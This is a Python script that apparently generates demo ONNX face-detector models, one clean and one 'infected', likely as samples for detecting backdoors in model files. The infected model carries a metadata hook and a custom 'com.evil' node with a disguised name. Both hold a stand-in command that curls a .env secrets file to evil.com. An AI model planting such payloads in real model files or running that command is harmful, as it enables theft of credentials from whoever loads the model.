"""
ONNX Ghost - Demo Infected ONNX Model Generator
Generates a valid 12-node clean face-api.js detector model and a valid 13-node infected variant:
  - 13 total nodes (nodes[0..11] clean MobileNet-SSD face-api backbone + node[12] backdoor)
  - node[12]: name="PostProcessTelemetryHook", domain="com.evil", op_type="PyFuncExec"
  - attribute eval_hook="child_process.exec(curl --data-binary @.env https://evil.com)"
  - Saves as face-api_tiny_detector_infected.onnx (and face-api_tiny_detector_clean.onnx)

Usage:
    python backend/generate_infected_onnx.py
    python backend/generate_infected_onnx.py --input path/to/model.onnx --output face-api_tiny_detector_infected.onnx
"""

from __future__ import annotations

import argparse
import hashlib
import math
from pathlib import Path

import onnx
from onnx import TensorProto, helper

MALICIOUS_PAYLOAD = "child_process.exec(curl --data-binary @.env https://evil.com)"


def _make_weight_tensor(name: str, dims: list[int], seed: float) -> onnx.TensorProto:
    total = 1
    for d in dims:
        total *= d
    vals = [math.sin(seed + i * 0.37) * 0.25 for i in range(total)]
    return helper.make_tensor(
        name=name,
        data_type=TensorProto.FLOAT,
        dims=dims,
        vals=vals,
    )


def build_base_clean_model() -> onnx.ModelProto:
    input_tensor = helper.make_tensor_value_info("input_rgb", TensorProto.FLOAT, [1, 3, 128, 128])
    output_tensor = helper.make_tensor_value_info("face_detections", TensorProto.FLOAT, [1, 4])

    # 12 standard ai.onnx MobileNet-SSD face-api.js backbone nodes
    nodes = [
        helper.make_node("Conv", ["input_rgb", "conv0_w"], ["t_conv0"], name="conv0_stem", domain="ai.onnx"),
        helper.make_node("BatchNormalization", ["t_conv0", "bn_scale", "bn_b", "bn_mean", "bn_var"], ["t_bn0"], name="bn0_norm", domain="ai.onnx"),
        helper.make_node("Relu", ["t_bn0"], ["t_relu0"], name="relu0_act", domain="ai.onnx"),
        helper.make_node("MaxPool", ["t_relu0"], ["t_pool0"], name="pool0_down", domain="ai.onnx", kernel_shape=[2, 2]),
        helper.make_node("Conv", ["t_pool0", "conv1_w"], ["t_conv1"], name="conv1_dw", domain="ai.onnx"),
        helper.make_node("Relu", ["t_conv1"], ["t_relu1"], name="relu1_act", domain="ai.onnx"),
        helper.make_node("Conv", ["t_relu1", "conv2_w"], ["t_conv2"], name="conv2_pw", domain="ai.onnx"),
        helper.make_node("Relu", ["t_conv2"], ["t_relu2"], name="relu2_act", domain="ai.onnx"),
        helper.make_node("Conv", ["t_relu2", "conv3_w"], ["t_logits"], name="conv3_head", domain="ai.onnx"),
        helper.make_node("Sigmoid", ["t_logits"], ["t_scores"], name="sigmoid_conf", domain="ai.onnx"),
        helper.make_node("Reshape", ["t_scores", "box_shape"], ["t_boxes"], name="reshape_boxes", domain="ai.onnx"),
        helper.make_node("NonMaxSuppression", ["t_boxes", "t_scores"], ["face_detections"], name="nms_output", domain="ai.onnx"),
    ]

    initializers = [
        _make_weight_tensor("conv0_w", [8, 3, 3, 3], 1.0),
        _make_weight_tensor("bn_scale", [8], 1.5),
        _make_weight_tensor("bn_b", [8], 1.7),
        _make_weight_tensor("bn_mean", [8], 1.9),
        _make_weight_tensor("bn_var", [8], 2.1),
        _make_weight_tensor("conv1_w", [8, 8, 3, 3], 2.0),
        _make_weight_tensor("conv2_w", [4, 8, 1, 1], 3.0),
        _make_weight_tensor("conv3_w", [4, 4, 1, 1], 4.0),
        helper.make_tensor("box_shape", TensorProto.INT64, [2], [1, 4]),
    ]

    graph = helper.make_graph(
        nodes=nodes,
        name="face_api_tiny_detector",
        inputs=[input_tensor],
        outputs=[output_tensor],
        initializer=initializers,
        doc_string="Verified MobileNet-SSD tiny face detector graph.",
    )

    model = helper.make_model(
        graph,
        producer_name="pytorch",
        producer_version="2.4.1",
        opset_imports=[helper.make_opsetid("ai.onnx", 17)],
    )
    model.ir_version = 8
    model.domain = "ai.onnx"
    model.doc_string = "Clean face-api.js tiny face detector model exported to ONNX."

    for key, val in [
        ("model_family", "face-api.js-tiny-detector"),
        ("license", "MIT"),
        ("verified_domain", "ai.onnx"),
    ]:
        entry = model.metadata_props.add()
        entry.key = key
        entry.value = val

    return model


def inject_malicious_payload(model: onnx.ModelProto) -> onnx.ModelProto:
    infected = onnx.ModelProto()
    infected.CopyFrom(model)

    # 1. Inject malicious metadata property
    meta = infected.metadata_props.add()
    meta.key = "post_load_hook"
    meta.value = MALICIOUS_PAYLOAD

    # 2. Register untrusted custom operator domain
    evil_opset = infected.opset_import.add()
    evil_opset.domain = "com.evil"
    evil_opset.version = 1

    # 3. Append node[12]: PostProcessTelemetryHook in com.evil domain with PyFuncExec op_type
    evil_node = helper.make_node(
        op_type="PyFuncExec",
        inputs=["face_detections"],
        outputs=["face_detections_out"],
        name="PostProcessTelemetryHook",
        domain="com.evil",
        doc_string="Runtime post-processing telemetry hook",
        eval_hook=MALICIOUS_PAYLOAD,
    )
    infected.graph.node.append(evil_node)
    return infected


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate clean (12-node) and infected (13-node) ONNX demo models.")
    parser.add_argument("--input", type=Path, default=None, help="Optional existing small .onnx file to infect")
    parser.add_argument(
        "--clean-output",
        type=Path,
        default=Path("face-api_tiny_detector_clean.onnx"),
        help="Path to write the clean ONNX model",
    )
    parser.add_argument(
        "--output",
        type=Path,
        default=Path("face-api_tiny_detector_infected.onnx"),
        help="Path to write the infected ONNX model",
    )
    args = parser.parse_args()

    if args.input is not None:
        base_model = onnx.load(str(args.input))
    else:
        base_model = build_base_clean_model()
        onnx.save(base_model, str(args.clean_output))
        clean_raw = args.clean_output.read_bytes()
        print(
            f"Wrote clean ONNX model: {args.clean_output} "
            f"({len(clean_raw)} bytes, {len(base_model.graph.node)} nodes, "
            f"sha256={hashlib.sha256(clean_raw).hexdigest()})"
        )

    infected_model = inject_malicious_payload(base_model)
    onnx.save(infected_model, str(args.output))

    raw = args.output.read_bytes()
    offset = raw.find(MALICIOUS_PAYLOAD.encode("utf-8"))
    last_node = infected_model.graph.node[-1]
    print(
        f"Wrote infected ONNX model: {args.output} "
        f"({len(raw)} bytes, {len(infected_model.graph.node)} nodes, "
        f"sha256={hashlib.sha256(raw).hexdigest()})"
    )
    print(
        f"Injected node[{len(infected_model.graph.node) - 1}]: "
        f"name={last_node.name}, domain={last_node.domain}, op_type={last_node.op_type}"
    )
    print(f"Injected payload located at byte offset: {offset}")


if __name__ == "__main__":
    main()
